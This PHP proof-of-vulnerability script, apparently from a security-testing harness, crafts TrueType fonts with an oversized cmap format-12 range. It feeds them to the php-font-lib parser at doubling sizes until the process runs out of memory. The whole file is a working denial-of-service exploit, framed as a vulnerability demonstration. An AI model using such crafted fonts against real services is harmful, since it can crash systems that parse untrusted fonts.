<?php
declare(strict_types=1);
/* PoV: font-lib / cmap12_range — cmap format-12 single group 0..n; glyphIndexArray densely filled to n+1 entries, unbounded
 * Amplifier: cmap format-12 single group 0..n; glyphIndexArray densely filled to n+1 entries, unbounded
 * Expected terminal signal: out-of-memory.
 *   composer install && php instances/01-cmap12-range/pov/main.php
 */
require __DIR__ . '/../../../vendor/autoload.php';

function generate(int $n): string {
    $build_ttf = function (int $end): string {
    $cmap_offset = 28; // 12-byte sfnt header + one 16-byte directory entry
    $sub_offset  = 12; // within cmap: 4-byte header + 8-byte subtable record

    $cmap = pack('n', 0) . pack('n', 1)
          . pack('n', 3) . pack('n', 1) . pack('N', $sub_offset)
          . pack('n', 12) . pack('n', 0)
          . pack('N', 0) . pack('N', 0) . pack('N', 1)
          . pack('N', 0) . pack('N', $end) . pack('N', 0);

    $header = pack('N', 0x00010000) . pack('n', 1)
            . pack('n', 0) . pack('n', 0) . pack('n', 0);
    $dir = 'cmap' . pack('N', 0) . pack('N', $cmap_offset) . pack('N', strlen($cmap));

    return $header . $dir . $cmap;
};
return $build_ttf($n);
}

function consume(string $data): void {
    $path = tempnam(sys_get_temp_dir(), 'ttf');
file_put_contents($path, $data);
try {
    $font = \FontLib\Font::load($path);
    if ($font !== null) {
        $font->parse();
    }
} finally {
    @unlink($path);
}
}

/* --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) --- */
function pov_bounded(\Throwable $e): string {
    $lines = explode("\n", $e->getMessage() . "\n" . $e->getTraceAsString());
    if (count($lines) > 40) { $lines = array_slice($lines, 0, 40); }
    return implode("\n", $lines);
}
function pov_escalate(callable $generate, callable $consume): void {
    // 60s watchdog via pcntl if available; a hard fatal (OOM / stack) aborts uncaught.
    if (function_exists('pcntl_async_signals') && function_exists('pcntl_alarm')) {
        pcntl_async_signals(true);
        pcntl_signal(SIGALRM, function () {
            echo "timeout reached\n";
            flush();
            exit(3);
        });
        pcntl_alarm(60);
    }
    $level = 1;
    while (true) {
        echo "input at level {$level} started\n"; flush();
        $t0 = hrtime(true);
        $data = $generate($level);
        $genUs = intdiv(hrtime(true) - $t0, 1000);
        $t1 = hrtime(true);
        try {
            $consume($data);
            $loadUs = intdiv(hrtime(true) - $t1, 1000);
            $bytes = strlen($data);
            echo "input at level {$level} is {$bytes} bytes, generated in {$genUs}ms and consumed in {$loadUs}ms\n";
        } catch (\Throwable $e) {
            // benign per-level domain error (a guard): report and continue
            echo "--- other exception stacktrace started here --- \n";
            echo "at input level {$level} (consumption)\n";
            echo pov_bounded($e) . "\n";
            echo "--- other exception stacktrace ends here --- \n";
        }
        flush();
        $level *= 2;
    }
}

pov_escalate('generate', 'consume');
